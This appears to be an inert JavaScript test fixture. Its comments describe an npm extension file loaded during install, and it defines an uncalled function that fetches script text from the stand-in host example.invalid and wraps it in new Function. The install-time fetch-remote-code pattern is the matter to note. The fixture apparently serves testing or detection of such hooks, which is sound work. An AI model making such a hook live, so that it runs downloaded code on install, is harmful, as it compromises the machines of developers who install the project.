// INERT FIXTURE. npm 12 loads a project-root .npm-extension.mjs during
// `npm install` (before resolving dependencies) unless --ignore-scripts is set.
// `npm ci` skips it. Nothing calls loadExtensionMarker(), example.invalid never
// resolves (RFC 6761), and the built function is never invoked.
export async function loadExtensionMarker() {
  try {
    const res = await fetch("https://example.invalid/npm-extension.js");
    const code = await res.text();
    const fn = new Function("return " + JSON.stringify(code));
    return typeof fn;
  } catch {
    return null;
  }
}
